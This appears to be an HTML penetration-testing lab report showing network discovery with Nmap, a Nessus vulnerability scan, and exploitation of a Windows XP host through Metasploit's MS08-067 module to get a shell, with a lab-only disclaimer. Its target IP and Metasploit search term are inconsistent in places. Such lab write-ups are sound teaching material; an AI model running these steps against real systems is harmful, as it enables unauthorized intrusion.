
  <header>
    <h1>🛡️ Penetration Testing Lab Report</h1>
    <p>Kali Linux | Nmap | Nessus | Metasploit</p>
  </header>

  <main>
    <h2>⚙️ Lab Environment</h2>
    <ul>
      <li><b>Attacker Machine:</b> Kali Linux</li>
      <li><b>Target Machine:</b> Windows XP (192.168.1.9)</li>
      <li><b>Tools Used:</b> Nmap, Nessus, Metasploit Framework</li>
   </ul>

   <h2>🔍 Step 1: Discover Network Information</h2>
    <pre><code>ifconfig</code></pre>
    
  <img width="758" height="373" alt="image" src="https://github.com/user-attachments/assets/3929f02f-b39b-407a-8efc-5ed8e429e7c6" />

   <h2>🌐 Step 2: Network Scanning with Nmap</h2>
    <pre><code>nmap -T5 -A -v 192.168.1.0/24 -oX network.xml</code></pre>
    <pre><code>nmap -sn 192.168.1.0/24</code></pre>

<img width="567" height="340" alt="image" src="https://github.com/user-attachments/assets/f497cd51-5982-46ba-9b1b-65ce047dfff7" />


    
   <pre><code>xsltproc ./network.xml -o ./test02.html</code></pre>

<img width="731" height="383" alt="image" src="https://github.com/user-attachments/assets/d063f8da-482f-4ee7-9fb0-902db7637002" />
<img width="1420" height="638" alt="image" src="https://github.com/user-attachments/assets/cc73831a-598b-402f-939d-114277f96d1d" />


   
  <div class="note">This helps identify live hosts, open ports, running services, and operating systems.</div>

   <h2>🛠️ Step 3: Start and Configure Nessus</h2>
    <pre><code>sudo systemctl start nessusd
sudo systemctl enable nessusd
sudo systemctl status nessusd</code></pre>

<img width="915" height="309" alt="image" src="https://github.com/user-attachments/assets/df8eeacb-ccdd-4cca-9efb-4d0b404a264d" />


<p>Open Nessus web interface:</p>
    <pre><code>http://localhost:8834/</code></pre>
    <ul>
      <li>Create a <b>New Scan → Basic Network Scan</b></li>
      <li>Target: <code>192.168.1.4</code></li>
      <li>Launch the scan</li>
      <li>View generated Vulnerability Report</li>

<img width="1705" height="709" alt="image" src="https://github.com/user-attachments/assets/b2254011-cee8-41ec-95c5-54ea9efce7da" />

      
  </ul>

   <h2>🎯 Step 4: Exploitation with Metasploit</h2>
    <pre><code>sudo su
msfconsole</code></pre>
    <pre><code>msf6 > search ms17
msf6 > use exploit/windows/smb/ms08_067_netapi
msf6 > set RHOST 192.168.1.4
msf6 > exploit</code></pre>
    <p>If successful, you gain a shell on the Windows XP machine.</p>

   <img width="1264" height="528" alt="image" src="https://github.com/user-attachments/assets/55772955-0b4e-4d85-baba-d5161429c023" />
   <img width="754" height="413" alt="image" src="https://github.com/user-attachments/assets/cc5daef0-cbfd-4c0a-b772-febab111d2b4" />
   <img width="952" height="531" alt="image" src="https://github.com/user-attachments/assets/97beff23-63c2-457c-88e5-dfb53a0116c5" />





  <h2>📊 Step 5: Post-Exploitation</h2>
    <pre><code>sysinfo</code></pre>

  <img width="622" height="181" alt="image" src="https://github.com/user-attachments/assets/62d66291-d765-4aca-9be1-bfeb87daebaf" />

  <p>At this stage, you are inside the Windows XP system. Screenshots and screen shares can be captured for reporting.</p>

  <img width="1684" height="768" alt="image" src="https://github.com/user-attachments/assets/162b1e9f-642c-4a63-b04d-c65dc4763e59" />


  <h2>📑 Summary</h2>
    <ul>
      <li>✅ Identified network range and active hosts</li>
      <li>✅ Performed service and OS detection using Nmap</li>
      <li>✅ Conducted vulnerability assessment with Nessus</li>
      <li>✅ Exploited MS08-067 NetAPI vulnerability using Metasploit</li>
      <li>✅ Gained shell access to target Windows XP system</li>
    </ul>

   <h2>⚠️ Disclaimer</h2>
    <p>This project was performed in a <b>controlled lab environment</b> for <b>educational purposes only</b>.  
    Unauthorized access to systems without permission is illegal.</p>
  </main>

  <footer>
    &copy; 2025 Penetration Testing Lab | Created for learning and documentation
  </footer>
</body>
</html>
